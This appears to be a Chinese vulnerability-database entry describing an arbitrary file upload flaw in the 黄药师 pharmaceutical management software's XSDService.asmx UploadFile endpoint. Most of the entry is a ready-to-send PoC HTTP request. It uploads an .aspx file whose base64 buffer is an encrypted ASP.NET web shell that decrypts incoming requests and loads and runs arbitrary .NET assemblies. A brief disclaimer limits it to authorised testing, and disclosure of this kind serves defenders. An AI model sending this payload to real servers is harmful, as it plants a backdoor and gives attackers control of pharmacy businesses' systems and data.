---
title: 黄药师药业管理软件 xsdservice 存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 黄药师药业管理软件
published: '2024-12-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8667.html
biupoc_url: https://poc.biu.life/ti/c6syRktyezCbCgyolWYw7N9J9zOSPka8VlPh9Zy4Z_QyyYMHPbc4_FCaYsO3l-odZkcujGKxpFU76xcN5U0uh0NCv_oKHIKqQ9hJkxAgzTV-ufauEHWeIYX7Ck6F5Ggh
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%BB%84%E8%8D%AF%E5%B8%88/%E8%8D%AF%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6UploadFile%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8667.html
- https://blog.csdn.net/jd_cx/article/details/148267572
- https://www.tutusec.com/545.html
- https://cn-sec.com/archives/3449196.html
- https://github.com/adysec/POC/blob/main/wpoc/%E9%BB%84%E8%8D%AF%E5%B8%88/%E8%8D%AF%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6XSDService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cvedetails.com/cve/CVE-2024-56829/
---

# 黄药师药业管理软件 xsdservice 存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c6syRktyezCbCgyolWYw7N9J9zOSPka8VlPh9Zy4Z_QyyYMHPbc4_FCaYsO3l-odZkcujGKxpFU76xcN5U0uh0NCv_oKHIKqQ9hJkxAgzTV-ufauEHWeIYX7Ck6F5Ggh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：黄药师药业管理软件
- **收录日期**：2024-12-30
- **PoC 状态**：Public

## 描述

黄药师药业管理软件是一款专为药品行业设计的综合管理软件，适用于药品批发企业、连锁药店、零售药店等多种场景。黄药师药业管理软件存在任意文件上传漏洞,攻击者可以通过该漏洞获取服务器权限。

## PoC

```http
POST /XSDService.asmx HTTP/1.1
Host: {{Hostname}}
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 1943
Content-Type: text/xml; charset=utf-8
Soapaction: "http://tempuri.org/UploadFile"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <UploadFile xmlns="http://tempuri.org/">
      <filePath>2</filePath>
      <fileName>33553.aspx</fileName>
      <buffer>PCVAIFBhZ2UgTGFuZ3VhZ2U9IkMjIiU+PCV0cnl7c3RyaW5nIGtleSA9ICIzYzZlMGI4YTljMTUyMjRhIjtieXRlW10gZGF0YSA9IG5ldyBTeXN0ZW0uU2VjdXJpdHkuQ3J5cHRvZ3JhcGh5LlJpam5kYWVsTWFuYWdlZCgpLkNyZWF0ZURlY3J5cHRvcihTeXN0ZW0uVGV4dC5FbmNvZGluZy5EZWZhdWx0LkdldEJ5dGVzKGtleSksIFN5c3RlbS5UZXh0LkVuY29kaW5nLkRlZmF1bHQuR2V0Qnl0ZXMoa2V5KSkuVHJhbnNmb3JtRmluYWxCbG9jayhDb250ZXh0LlJlcXVlc3QuQmluYXJ5UmVhZChDb250ZXh0LlJlcXVlc3QuVG90YWxCeXRlcyksIDAsIENvbnRleHQuUmVxdWVzdC5Db250ZW50TGVuZ3RoKTtpZiAoQ29udGV4dC5BcHBsaWNhdGlvblsie3BheWxvYWRTdG9yZU5hbWV9Il0gPT0gbnVsbCl7IENvbnRleHQuQXBwbGljYXRpb25bIntwYXlsb2FkU3RvcmVOYW1lfSJdID0gKFN5c3RlbS5SZWZsZWN0aW9uLkFzc2VtYmx5KXR5cGVvZihTeXN0ZW0uUmVmbGVjdGlvbi5Bc3NlbWJseSkuR2V0TWV0aG9kKCJMb2FkIiwgbmV3IFN5c3RlbS5UeXBlW10geyB0eXBlb2YoYnl0ZVtdKSB9KS5JbnZva2UobnVsbCwgbmV3IG9iamVjdFtdIHsgZGF0YSB9KTt9ZWxzZXsgb2JqZWN0IG8gPSAoKFN5c3RlbS5SZWZsZWN0aW9uLkFzc2VtYmx5KUNvbnRleHQuQXBwbGljYXRpb25bIntwYXlsb2FkU3RvcmVOYW1lfSJdKS5DcmVhdGVJbnN0YW5jZSgiTFkiKTsgU3lzdGVtLklPLk1lbW9yeVN0cmVhbSBvdXRTdHJlYW0gPSBuZXcgU3lzdGVtLklPLk1lbW9yeVN0cmVhbSgpO28uRXF1YWxzKG91dFN0cmVhbSk7IG8uRXF1YWxzKGRhdGEpO28uVG9TdHJpbmcoKTtieXRlW10gciA9IG91dFN0cmVhbS5Ub0FycmF5KCk7b3V0U3RyZWFtLkRpc3Bvc2UoKTtDb250ZXh0LlJlc3BvbnNlLkJpbmFyeVdyaXRlKG5ldyBTeXN0ZW0uU2VjdXJpdHkuQ3J5cHRvZ3JhcGh5LlJpam5kYWVsTWFuYWdlZCgpLkNyZWF0ZUVuY3J5cHRvcihTeXN0ZW0uVGV4dC5FbmNvZGluZy5EZWZhdWx0LkdldEJ5dGVzKGtleSksIFN5c3RlbS5UZXh0LkVuY29kaW5nLkRlZmF1bHQuR2V0Qnl0ZXMoa2V5KSkuVHJhbnNmb3JtRmluYWxCbG9jayhyLCAwLCByLkxlbmd0aCkpO319Y2F0Y2goU3lzdGVtLkV4Y2VwdGlvbil7fQ0KJT4=</buffer>
      <Offset>1</Offset>
    </UploadFile>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2024/2024_黄药师药业管理软件-xsdservice-存在任意文件上传漏洞.http`](../../pocs/2024/2024_黄药师药业管理软件-xsdservice-存在任意文件上传漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%BB%84%E8%8D%AF%E5%B8%88/%E8%8D%AF%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6UploadFile%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8667.html
- https://blog.csdn.net/jd_cx/article/details/148267572
- https://www.tutusec.com/545.html
- https://cn-sec.com/archives/3449196.html
- https://github.com/adysec/POC/blob/main/wpoc/%E9%BB%84%E8%8D%AF%E5%B8%88/%E8%8D%AF%E4%B8%9A%E7%AE%A1%E7%90%86%E8%BD%AF%E4%BB%B6XSDService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cvedetails.com/cve/CVE-2024-56829/
